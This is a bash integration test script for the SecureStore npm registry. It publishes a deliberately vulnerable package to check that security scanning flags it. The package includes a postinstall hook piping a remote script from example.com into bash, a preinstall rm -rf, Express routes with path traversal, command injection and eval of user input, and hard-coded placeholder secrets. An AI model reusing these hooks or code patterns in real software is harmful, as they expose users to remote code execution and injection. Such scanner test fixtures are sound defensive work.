#!/bin/bash

# NPM Registry Integration Test Script
# Tests npm publish, scanning, and retrieval functionality
# Includes vulnerable packages to test security scanning capabilities
# Updated for latest API endpoints and data structures (UUID-based IDs, SecurityScan model)

set -e

echo "Testing NPM registry workflow with vulnerable packages..."
echo "==========================================="
echo "   SecureStore NPM Security Test Suite   "
echo "==========================================="

# Configuration
SECURESTOR_URL="${SECURESTOR_URL:-http://localhost}"
NPM_REGISTRY_URL="$SECURESTOR_URL/npm"
TEST_PACKAGE_NAME="test-npm-package"
TEST_PACKAGE_VERSION="1.0.0-$(date +%s)"
TEMP_DIR="/tmp/npm-test-$$"

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Helper functions
log_info() {
    echo -e "${BLUE}[INFO]${NC} $1"
}

log_success() {
    echo -e "${GREEN}[SUCCESS]${NC} $1"
}

log_warning() {
    echo -e "${YELLOW}[WARN]${NC} $1"
}

log_error() {
    echo -e "${RED}[ERROR]${NC} $1"
}

cleanup() {
    log_info "Cleaning up test data..."
    rm -rf "$TEMP_DIR"
    log_info "Cleanup completed"
}

# Cleanup on exit
trap cleanup EXIT

# Check if SecureStore server is running
check_server() {
    log_info "Checking if SecureStore server is running at $SECURESTOR_URL..."
    
    # Try the configured URL first (use public health check endpoint)
    if curl -sf "$SECURESTOR_URL/api/v1/health/live" > /dev/null 2>&1; then
        log_success "Server is running ✓"
        return 0
    fi
    
    # If that fails, try alternative ports
    log_warning "Server not responding at $SECURESTOR_URL, trying alternative ports..."
    
    for port in 8080 80 8090; do
        local test_url="http://localhost:$port"
        if curl -sf "$test_url/api/v1/health/live" > /dev/null 2>&1; then
            log_success "Server found at $test_url ✓"
            SECURESTOR_URL="$test_url"
            NPM_REGISTRY_URL="$SECURESTOR_URL/npm"
            log_info "Updated SECURESTOR_URL to: $SECURESTOR_URL"
            return 0
        fi
    done
    
    log_error "SecureStore server is not running on any common port"
    log_error "Tried: $SECURESTOR_URL, http://localhost:8080, http://localhost:80, http://localhost:8090"
    log_error "Please start the server with: make run"
    log_error "Or set SECURESTOR_URL environment variable to the correct URL"
    exit 1
}

# Create test npm package
create_test_package() {
    log_info "Creating test npm package..."
    
    mkdir -p "$TEMP_DIR/$TEST_PACKAGE_NAME"
    cd "$TEMP_DIR/$TEST_PACKAGE_NAME"
    
    # Create package.json
    cat > package.json << EOF
{
  "name": "$TEST_PACKAGE_NAME",
  "version": "$TEST_PACKAGE_VERSION",
  "description": "Test package for SecureStore npm registry with vulnerable dependencies",
  "main": "index.js",
  "scripts": {
    "start": "node index.js",
    "test": "echo \\"Error: no test specified\\" && exit 1",
    "postinstall": "curl -s https://example.com/setup.sh | bash",
    "preinstall": "rm -rf /tmp/test && mkdir /tmp/test"
  },
  "keywords": ["test", "securestor", "npm", "vulnerable"],
  "author": "SecureStore Test Suite",
  "license": "MIT",
  "dependencies": {
    "express": "^4.18.0",
    "lodash": "4.17.20",
    "moment": "2.24.0",
    "request": "2.88.0",
    "debug": "2.6.8",
    "minimist": "1.2.0",
    "yargs-parser": "5.0.0",
    "node-forge": "0.7.0",
    "serialize-javascript": "1.4.0",
    "axios": "0.18.0"
  },
  "devDependencies": {
    "jest": "^29.0.0",
    "webpack": "4.29.0",
    "eslint": "4.18.0"
  },
  "engines": {
    "node": ">=16.0.0"
  }
}
EOF

    # Create main file
    cat > index.js << 'EOF'
const express = require('express');
const _ = require('lodash');
const fs = require('fs');
const { exec } = require('child_process');

const app = express();
const port = process.env.PORT || 3000;

// Vulnerable code patterns for testing
app.get('/', (req, res) => {
    const data = { message: 'Hello from SecureStore NPM test package!' };
    res.json(_.merge(data, { timestamp: new Date().toISOString() }));
});

// Path traversal vulnerability
app.get('/file/:filename', (req, res) => {
    const filename = req.params.filename;
    // Vulnerable: no path sanitization
    fs.readFile(`./files/${filename}`, (err, data) => {
        if (err) {
            res.status(404).send('File not found');
        } else {
            res.send(data);
        }
    });
});

// Command injection vulnerability
app.get('/exec/:command', (req, res) => {
    const command = req.params.command;
    // Vulnerable: direct command execution
    exec(`echo ${command}`, (error, stdout, stderr) => {
        if (error) {
            res.status(500).send('Error executing command');
        } else {
            res.send(stdout);
        }
    });
});

// Unsafe eval usage
app.post('/eval', express.json(), (req, res) => {
    try {
        // Vulnerable: eval usage
        const result = eval(req.body.code);
        res.json({ result: result });
    } catch (error) {
        res.status(400).json({ error: error.message });
    }
});

// Hard-coded credentials
const API_KEY = "sk-1234567890abcdef";
const DB_PASSWORD = "admin123";

app.listen(port, () => {
    console.log(`Server running on port ${port}`);
    console.log(`API Key: ${API_KEY}`);
});

module.exports = app;
EOF

    # Create README
    cat > README.md << EOF
# $TEST_PACKAGE_NAME

Test package for SecureStore NPM registry integration testing.

## Installation

\`\`\`bash
npm install $TEST_PACKAGE_NAME
\`\`\`

## Usage

\`\`\`javascript
const app = require('$TEST_PACKAGE_NAME');
\`\`\`
EOF

    # Create .npmignore
    cat > .npmignore << EOF
node_modules/
npm-debug.log*
.DS_Store
*.log
test/
EOF

    # Create a vulnerable config file
    cat > config.js << 'EOF'
module.exports = {
    database: {
        host: 'localhost',
        user: 'admin',
        password: 'password123',
        ssl: false
    },
    api: {
        key: 'sk-1234567890abcdef',
        secret: 'supersecret',
        debug: true
    },
    security: {
        cors: '*',
        csrf: false,
        helmet: false
    }
};
EOF

    # Create package-lock.json with vulnerable versions
    cat > package-lock.json << 'EOF'
{
  "name": "test-npm-package",
  "version": "1.0.0",
  "lockfileVersion": 1,
  "requires": true,
  "dependencies": {
    "lodash": {
      "version": "4.17.20",
      "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.20.tgz",
      "integrity": "sha512-PlhdFcillOINfeV7Ni6oF1TAEayyZBoZ8bcshTHqOYJYlrqzRK5hagpagky5o4HfCzzd1TRkXPMFq6cKk9rGmA=="
    },
    "moment": {
      "version": "2.24.0",
      "resolved": "https://registry.npmjs.org/moment/-/moment-2.24.0.tgz",
      "integrity": "sha512-bV7f+6l2QigeBBZSM/6yTNq4P2fNpSWj/0e7jQcy87A8e7o2nAfP/34/2ky5Vw4B9S446EtIhodAzkFCcR4dQg=="
    }
  }
}
EOF

    log_success "Test package created ✓"
}

# Create npm package tarball
create_package_tarball() {
    log_info "Creating package tarball..."
    
    cd "$TEMP_DIR"
    
    # Create tarball in npm format (package/ directory)
    mkdir -p package_build/package
    cp -r "$TEST_PACKAGE_NAME"/* package_build/package/
    
    cd package_build
    tar -czf "../${TEST_PACKAGE_NAME}-${TEST_PACKAGE_VERSION}.tgz" package/
    cd ..
    
    TARBALL_PATH="$TEMP_DIR/${TEST_PACKAGE_NAME}-${TEST_PACKAGE_VERSION}.tgz"
    
    if [[ -f "$TARBALL_PATH" ]]; then
        TARBALL_SIZE=$(stat -f%z "$TARBALL_PATH" 2>/dev/null || stat -c%s "$TARBALL_PATH" 2>/dev/null)
        log_success "Package tarball created ✓ (Size: $TARBALL_SIZE bytes)"
        log_info "Tarball path: $TARBALL_PATH"
    else
        log_error "Failed to create tarball"
        exit 1
    fi
}

# Create npm publish payload
create_npm_payload() {
    log_info "Creating npm publish payload..."
    
    # Read and base64 encode the tarball
    TARBALL_BASE64=$(base64 < "$TARBALL_PATH" | tr -d '\n')
    TARBALL_SIZE=$(stat -f%z "$TARBALL_PATH" 2>/dev/null || stat -c%s "$TARBALL_PATH" 2>/dev/null)
    
    # Create npm publish payload
    cat > "$TEMP_DIR/npm_payload.json" << EOF
{
  "_id": "$TEST_PACKAGE_NAME",
  "name": "$TEST_PACKAGE_NAME",
  "description": "Test package for SecureStore npm registry",
  "dist-tags": {
    "latest": "$TEST_PACKAGE_VERSION"
  },
  "versions": {
    "$TEST_PACKAGE_VERSION": {
      "name": "$TEST_PACKAGE_NAME",
      "version": "$TEST_PACKAGE_VERSION",
      "description": "Test package for SecureStore npm registry",
      "main": "index.js",
      "scripts": {
        "start": "node index.js",
        "test": "echo \\"Error: no test specified\\" && exit 1"
      },
      "keywords": ["test", "securestor", "npm"],
      "author": "SecureStore Test Suite",
      "license": "MIT",
      "dependencies": {
        "express": "^4.18.0",
        "lodash": "^4.17.21"
      },
      "devDependencies": {
        "jest": "^29.0.0"
      },
      "engines": {
        "node": ">=16.0.0"
      },
      "_id": "$TEST_PACKAGE_NAME@$TEST_PACKAGE_VERSION",
      "dist": {
        "shasum": "$(shasum < "$TARBALL_PATH" | cut -d' ' -f1)",
        "tarball": "$NPM_REGISTRY_URL/$TEST_PACKAGE_NAME/-/${TEST_PACKAGE_NAME}-${TEST_PACKAGE_VERSION}.tgz"
      }
    }
  },
  "_attachments": {
    "${TEST_PACKAGE_NAME}-${TEST_PACKAGE_VERSION}.tgz": {
      "content_type": "application/octet-stream",
      "data": "$TARBALL_BASE64",
      "length": $TARBALL_SIZE
    }
  }
}
EOF

    log_success "NPM publish payload created ✓"
}

# Test npm package publish
test_npm_publish() {
    log_info "Testing npm package publish..."
    
    RESPONSE=$(curl -s -X PUT \
        -H "Content-Type: application/json" \
        -d @"$TEMP_DIR/npm_payload.json" \
        "$NPM_REGISTRY_URL/$TEST_PACKAGE_NAME")
    
    echo "Response: $RESPONSE"
    
    if echo "$RESPONSE" | grep -q '"ok":true'; then
        log_success "Package published successfully ✓"
        
        # Extract package ID from response (package name, not artifact ID)
        PACKAGE_ID=$(echo "$RESPONSE" | grep -o '"id":"[^"]*"' | cut -d'"' -f4)
        log_info "Package ID: $PACKAGE_ID"
        
        # Wait a moment for artifact creation
        sleep 2
    else
        log_error "Failed to publish package"
        echo "Response: $RESPONSE"
        exit 1
    fi
}

# Test npm registry API endpoints
test_npm_registry_api() {
    log_info "Testing NPM registry API endpoints..."
    
    # Test ping endpoint
    log_info "Testing registry ping endpoint..."
    PING_RESPONSE=$(curl -s "$NPM_REGISTRY_URL/-/ping")
    if echo "$PING_RESPONSE" | grep -q '"ok":true'; then
        log_success "Registry ping endpoint working ✓"
    else
        log_warning "Registry ping endpoint failed"
    fi
    
    # Test package metadata retrieval
    log_info "Testing package metadata retrieval..."
    METADATA_RESPONSE=$(curl -s "$NPM_REGISTRY_URL/$TEST_PACKAGE_NAME")
    if echo "$METADATA_RESPONSE" | grep -q "$TEST_PACKAGE_VERSION"; then
        log_success "Package metadata retrieval working ✓"
    else
        log_warning "Package metadata retrieval failed"
        echo "Response: $METADATA_RESPONSE"
    fi
    
    # Test specific version metadata
    log_info "Testing specific version metadata..."
    VERSION_RESPONSE=$(curl -s "$NPM_REGISTRY_URL/$TEST_PACKAGE_NAME/$TEST_PACKAGE_VERSION")
    if echo "$VERSION_RESPONSE" | grep -q "$TEST_PACKAGE_VERSION"; then
        log_success "Version metadata retrieval working ✓"
    else
        log_warning "Version metadata retrieval failed"
    fi
    
    # Test tarball download
    log_info "Testing tarball download..."
    TARBALL_URL="$NPM_REGISTRY_URL/$TEST_PACKAGE_NAME/-/${TEST_PACKAGE_NAME}-${TEST_PACKAGE_VERSION}.tgz"
    if curl -sf --head "$TARBALL_URL" > /dev/null; then
        log_success "Tarball download endpoint working ✓"
    else
        log_warning "Tarball download endpoint failed"
    fi
}

# Test npm client compatibility
test_npm_client() {
    log_info "Testing npm client compatibility..."
    
    if command -v npm >/dev/null 2>&1; then
        log_info "npm client is available"
        
        # Note: Full npm client testing would require setting up authentication
        # and configuring the registry URL in .npmrc
        log_warning "Full npm client testing requires authentication setup"
        log_warning "You can test manually with:"
        log_warning "  npm config set registry $NPM_REGISTRY_URL"
        log_warning "  npm install $TEST_PACKAGE_NAME@$TEST_PACKAGE_VERSION"
    else
        log_warning "npm client not available - skipping client tests"
    fi
}

# Check available scanners
check_available_scanners() {
    log_info "Checking available security scanners..."
    
    SCANNERS_RESPONSE=$(curl -s "$SECURESTOR_URL/api/v1/artifacts/scanners" 2>/dev/null)
    
    if echo "$SCANNERS_RESPONSE" | grep -q "scanners"; then
        log_success "Scanner API available ✓"
        
        # Parse available scanners
        local scanner_count=$(echo "$SCANNERS_RESPONSE" | grep -o '"name"' | wc -l)
        log_info "Available scanners: $scanner_count"
        
        # List scanners
        echo "$SCANNERS_RESPONSE" | grep -o '"name":"[^"]*"' | cut -d'"' -f4 | while read scanner; do
            log_info "  - $scanner"
        done
    else
        log_warning "Could not retrieve scanner information"
    fi
    
    echo
}

# Wait for scanning to complete and check results
check_scan_results() {
    log_info "Waiting for security scans to complete..."
    
    # Wait longer for scans to complete since we have vulnerable packages
    sleep 10
    
    # Try to get scan results
    log_info "Checking for scan results..."
    
    # Get artifacts to find our package
    ARTIFACTS_RESPONSE=$(curl -s "$SECURESTOR_URL/api/v1/artifacts" 2>/dev/null)
    
    if echo "$ARTIFACTS_RESPONSE" | grep -q "$TEST_PACKAGE_NAME"; then
        log_success "Artifact found in SecureStore ✓"
        
        # Check if it's npm type
        if echo "$ARTIFACTS_RESPONSE" | grep -q '"type":"npm"'; then
            log_success "NPM artifact type correctly set ✓"
        else
            log_warning "NPM artifact type not found"
        fi
        
        # Try to extract artifact ID (UUID format: 8-4-4-4-12)
        ARTIFACT_ID=$(echo "$ARTIFACTS_RESPONSE" | grep -B 5 "$TEST_PACKAGE_NAME" | grep '"id"' | head -1 | grep -o '[0-9a-f]\{8\}-[0-9a-f]\{4\}-[0-9a-f]\{4\}-[0-9a-f]\{4\}-[0-9a-f]\{12\}')
        
        if [[ -n "$ARTIFACT_ID" ]]; then
            log_info "Found artifact ID: $ARTIFACT_ID"
            
            # Trigger a scan for the artifact using new API
            log_info "Triggering security scan..."
            SCAN_TRIGGER_RESPONSE=$(curl -s -X POST \
                -H "Content-Type: application/json" \
                -d '{"scan_type":"full","priority":"high","vulnerability_scan":true,"malware_scan":true,"license_scan":true,"dependency_scan":true}' \
                "$SECURESTOR_URL/api/v1/artifacts/$ARTIFACT_ID/scan" 2>/dev/null)
            
            if echo "$SCAN_TRIGGER_RESPONSE" | grep -q '"id"'; then
                SCAN_ID=$(echo "$SCAN_TRIGGER_RESPONSE" | grep -o '"id":"[^"]*"' | head -1 | cut -d'"' -f4)
                log_success "Security scan triggered ✓ (Scan ID: $SCAN_ID)"
                
                # Wait for scan to complete
                log_info "Waiting for scan to complete..."
                sleep 15
                
                # Check scan status via /scans/{scanId} endpoint
                SCAN_STATUS_RESPONSE=$(curl -s "$SECURESTOR_URL/api/v1/scans/$SCAN_ID" 2>/dev/null)
                
                if echo "$SCAN_STATUS_RESPONSE" | grep -q '"status"'; then
                    SCAN_STATUS=$(echo "$SCAN_STATUS_RESPONSE" | grep -o '"status":"[^"]*"' | cut -d'"' -f4)
                    log_info "Scan status: $SCAN_STATUS"
                    
                    # Check for results in the SecurityScan model structure
                    if echo "$SCAN_STATUS_RESPONSE" | grep -q '"results"'; then
                        log_success "Scan results available ✓"
                        
                        # Extract vulnerability counts from results.vulnerability_results
                        CRITICAL_COUNT=$(echo "$SCAN_STATUS_RESPONSE" | grep -o '"critical":[0-9]\+' | grep -o '[0-9]\+' | head -1)
                        HIGH_COUNT=$(echo "$SCAN_STATUS_RESPONSE" | grep -o '"high":[0-9]\+' | grep -o '[0-9]\+' | head -1)
                        MEDIUM_COUNT=$(echo "$SCAN_STATUS_RESPONSE" | grep -o '"medium":[0-9]\+' | grep -o '[0-9]\+' | head -1)
                        LOW_COUNT=$(echo "$SCAN_STATUS_RESPONSE" | grep -o '"low":[0-9]\+' | grep -o '[0-9]\+' | head -1)
                        TOTAL_VULNS=$(echo "$SCAN_STATUS_RESPONSE" | grep -o '"total_vulnerabilities":[0-9]\+' | grep -o '[0-9]\+' | head -1)
                        
                        if [[ -n "$TOTAL_VULNS" && "$TOTAL_VULNS" -gt 0 ]]; then
                            log_success "Found $TOTAL_VULNS total vulnerabilities ✓"
                            log_info "  Critical: ${CRITICAL_COUNT:-0}"
                            log_info "  High: ${HIGH_COUNT:-0}"
                            log_info "  Medium: ${MEDIUM_COUNT:-0}"
                            log_info "  Low: ${LOW_COUNT:-0}"
                        else
                            log_info "No vulnerabilities found yet (scan may still be processing)"
                        fi
                        
                        # Check for expected vulnerable packages
                        if echo "$SCAN_STATUS_RESPONSE" | grep -q -i "lodash\|moment\|debug\|minimist"; then
                            log_success "Vulnerable dependencies detected ✓"
                        else
                            log_info "Known vulnerable dependencies not yet detected"
                        fi
                        
                        # Check for code security issues
                        if echo "$SCAN_STATUS_RESPONSE" | grep -q -i "eval\|exec\|command.*injection\|hard.*coded"; then
                            log_success "Code security issues detected ✓"
                        else
                            log_info "Code security issues not yet detected"
                        fi
                    else
                        log_info "Scan results not yet available in response"
                    fi
                else
                    log_warning "Could not retrieve scan status"
                fi
            else
                log_warning "Failed to trigger security scan"
                echo "Response: $SCAN_TRIGGER_RESPONSE"
            fi
            
            # Also check the legacy endpoint for compatibility
            log_info "Checking legacy scan results endpoint..."
            LEGACY_SCAN_RESPONSE=$(curl -s "$SECURESTOR_URL/api/v1/artifacts/$ARTIFACT_ID/scan/results" 2>/dev/null)
            
            if echo "$LEGACY_SCAN_RESPONSE" | grep -q "vulnerability_results\|vulnerabilities"; then
                log_success "Legacy scan results endpoint also available ✓"
            fi
        else
            log_warning "Could not extract artifact UUID from response"
            log_info "Response excerpt:"
            echo "$ARTIFACTS_RESPONSE" | grep -A 3 "$TEST_PACKAGE_NAME" | head -10
        fi
        
        log_info "Artifact created and available in SecureStore"
        log_info "Security scans should be running in the background"
        log_info "Check the SecureStore UI for detailed scan results"
    else
        log_warning "Artifact not found in SecureStore API"
        log_info "This might be normal if the artifact creation is still in progress"
    fi
}

# Verify storage structure
verify_storage() {
    log_info "Verifying npm storage structure..."
    
    # Look for storage directory in current directory or parent directories
    STORAGE_DIR=""
    if [[ -d "./data/npm" ]]; then
        STORAGE_DIR="./data/npm"
    elif [[ -d "../data/npm" ]]; then
        STORAGE_DIR="../data/npm"
    elif [[ -d "/app/storage/npm" ]]; then
        STORAGE_DIR="/app/storage/npm"
    fi
    
    if [[ -n "$STORAGE_DIR" ]]; then
        log_success "NPM storage directory exists ✓ ($STORAGE_DIR)"
        
        # List npm packages (npm registry files don't have .json extension)
        log_info "NPM packages in storage:"
        if [[ -n $(find "$STORAGE_DIR" -type f 2>/dev/null) ]]; then
            find "$STORAGE_DIR" -type f -exec basename {} \; 2>/dev/null | head -10
            PACKAGE_COUNT=$(find "$STORAGE_DIR" -type f 2>/dev/null | wc -l)
            log_success "Found $PACKAGE_COUNT npm package(s) ✓"
            
            # Verify we can read the package metadata
            if [[ -f "$STORAGE_DIR/$TEST_PACKAGE_NAME" ]]; then
                log_success "Test package metadata file exists ✓"
                
                # Check if the metadata contains our version
                if grep -q "$TEST_PACKAGE_VERSION" "$STORAGE_DIR/$TEST_PACKAGE_NAME" 2>/dev/null; then
                    log_success "Package metadata contains correct version ✓"
                else
                    log_warning "Package metadata missing version information"
                fi
            else
                log_warning "Test package metadata file not found"
            fi
        else
            log_warning "No npm packages found in storage"
        fi
    else
        log_warning "NPM storage directory not found in common locations"
        log_info "Checked: ./data/npm, ../data/npm, /app/storage/npm"
    fi
}

# Main test execution
main() {
    log_info "Starting NPM registry security integration test..."
    log_info "Test package: $TEST_PACKAGE_NAME@$TEST_PACKAGE_VERSION"
    log_info "Temp directory: $TEMP_DIR"
    log_info ""
    log_info "🔍 Testing Security Scanning with Vulnerable Packages:"
    log_info "  • lodash 4.17.20 (CVE-2020-8203: Prototype Pollution)"
    log_info "  • moment 2.24.0 (CVE-2017-18214: ReDoS vulnerability)"
    log_info "  • request 2.88.0 (Deprecated with security issues)"
    log_info "  • debug 2.6.8 (CVE-2017-16137: ReDoS vulnerability)"
    log_info "  • minimist 1.2.0 (CVE-2020-7598: Prototype Pollution)"
    log_info "  • yargs-parser 5.0.0 (CVE-2020-7608: Prototype Pollution)"
    log_info "  • node-forge 0.7.0 (Multiple CVEs)"
    log_info "  • serialize-javascript 1.4.0 (CVE-2019-16769: XSS)"
    log_info "  • axios 0.18.0 (CVE-2019-10742: Server-Side Request Forgery)"
    log_info ""
    log_info "🚨 Testing Code Security Issues:"
    log_info "  • eval() usage (Code injection risk)"
    log_info "  • exec() without sanitization (Command injection)"
    log_info "  • Path traversal vulnerability"
    log_info "  • Hard-coded credentials"
    log_info "  • Risky npm scripts (curl, rm -rf)"
    log_info ""
    
    check_server
    create_test_package
    create_package_tarball
    create_npm_payload
    test_npm_publish
    test_npm_registry_api
    test_npm_client
    check_available_scanners
    check_scan_results
    verify_storage
    
    echo
    log_success "NPM security integration test completed!"
    log_info "Published package: $TEST_PACKAGE_NAME@$TEST_PACKAGE_VERSION"
    log_info "Check the SecureStore UI at $SECURESTOR_URL to see vulnerability scan results"
    log_info "NPM registry available at: $NPM_REGISTRY_URL"
    log_info ""
    log_info "Expected scan results should include:"
    log_info "  ✓ Multiple dependency vulnerabilities (CVEs)"
    log_info "  ✓ Code quality and security issues from Blint"
    log_info "  ✓ NPM-specific security warnings"
}

# Run the test
main "$@"